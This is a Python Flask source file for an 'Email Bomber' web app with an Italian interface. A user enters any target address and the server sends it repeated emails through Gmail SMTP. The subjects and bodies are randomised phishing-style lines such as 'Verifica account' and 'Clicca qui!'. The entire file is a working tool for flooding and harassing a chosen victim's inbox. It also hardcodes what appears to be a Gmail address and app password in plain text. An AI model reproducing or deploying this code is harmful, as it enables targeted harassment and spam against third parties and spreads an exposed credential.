from flask import Flask, jsonify, request
import os
import random
import smtplib
import ssl
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart

app = Flask(__name__)

MY_EMAIL = 'jjbbbvc567@gmail.com'
MY_PASSWORD = 'afktnkfyaxifhbcp'

def send_email(to_email, subject, body):
    try:
        msg = MIMEMultipart()
        msg['From'] = MY_EMAIL
        msg['To'] = to_email
        msg['Subject'] = subject
        msg.attach(MIMEText(body, 'plain', 'utf-8'))
        
        context = ssl.create_default_context()
        server = smtplib.SMTP('smtp.gmail.com', 587, timeout=10)
        server.starttls(context=context)
        server.login(MY_EMAIL, MY_PASSWORD)
        server.sendmail(MY_EMAIL, to_email, msg.as_string())
        server.quit()
        
        return {"ok": True}
    except Exception as e:
        return {"ok": False, "error": str(e)}

@app.route('/')
def home():
    return '''<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Email Bomber</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:-apple-system,sans-serif;background:#0f0f23;color:#fff;display:flex;align-items:center;justify-content:center;min-height:100vh;padding:20px}
.container{background:#1a1a3e;border-radius:20px;padding:30px;width:100%;max-width:400px;text-align:center}
h1{font-size:28px;margin-bottom:20px}
input{width:100%;padding:15px;border:none;border-radius:10px;background:#2a2a5e;color:#fff;font-size:16px;margin-bottom:15px;text-align:center}
button{width:100%;padding:15px;border:none;border-radius:10px;background:#ff4444;color:#fff;font-size:18px;font-weight:bold;cursor:pointer;margin-bottom:10px}
button:hover{background:#ff6666}
.status{padding:15px;border-radius:10px;margin-top:15px;display:none;font-size:14px}
.ok{background:#1a4a1a;color:#4ade80}
.err{background:#4a1a1a;color:#f87171}
.counter{font-size:48px;font-weight:bold;color:#ff4444;margin:20px 0}
</style>
</head>
<body>
<div class="container">
<h1>💣 EMAIL BOMBER</h1>
<input type="email" id="email" placeholder="Email persona">
<div class="counter" id="counter">0</div>
<button onclick="bombarda()">💣 BOMBARDA</button>
<button onclick="test()" style="background:#4a4aff">📧 TEST</button>
<div class="status" id="status"></div>
</div>
<script>
function show(msg,ok){
var s=document.getElementById("status");
s.textContent=msg;
s.className="status "+(ok?"ok":"err");
s.style.display="block";
}
function test(){
show("Test in corso...",true);
fetch("/api/test").then(function(r){return r.json()}).then(function(d){
if(d.ok){show("✅ Funziona!",true)}else{show("❌ "+d.error,false)}
});
}
function bombarda(){
var email=document.getElementById("email").value;
if(!email){show("❌ Metti un email!",false);return}
show("💣 Bombardamento...",true);
document.getElementById("counter").textContent="0";
fetch("/api/send",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({email:email,count:10})}).then(function(r){return r.json()}).then(function(d){
if(d.ok){
show("✅ "+d.sent+"/"+d.total+" email inviate!",true);
document.getElementById("counter").textContent=d.sent;
}else{show("❌ "+d.error,false)}
});
}
</script>
</body>
</html>'''

@app.route('/api/test')
def api_test():
    result = send_email(MY_EMAIL, 'Test Bomber', 'Funziona!')
    return jsonify(result)

@app.route('/api/send', methods=['POST'])
def api_send():
    data = request.json
    email = data.get('email', '')
    count = data.get('count', 10)
    
    subjects = ['Offerta!', 'Fattura', 'Ordine confermato', 'Account', 'Newsletter', 'Promo', 'Avviso', 'Notifica', 'Aggiornamento', 'Ricordo']
    bodies = ['Clicca qui!', 'Allegato incluso', 'Tutto ok', 'Verifica account', 'Novità', 'Sconto 50%', 'Importante', 'Hai una notifica', 'Aggiornamenti disponibili', 'Non dimenticare']
    
    sent = 0
    errors = []
    
    for i in range(count):
        subj = random.choice(subjects) + ' #' + str(i)
        bod = random.choice(bodies)
        result = send_email(email, subj, bod)
        if result.get('ok'):
            sent += 1
        else:
            errors.append(result.get('error', ''))
        import time
        time.sleep(0.5)
    
    return jsonify({
        'ok': sent > 0,
        'sent': sent,
        'total': count,
        'errors': errors[:3]
    })

@app.route('/debug')
def debug():
    result = send_email(MY_EMAIL, 'Debug', 'Test debug')
    return jsonify(result)

port = int(os.environ.get('PORT', 10000))
app.run(host='0.0.0.0', port=port)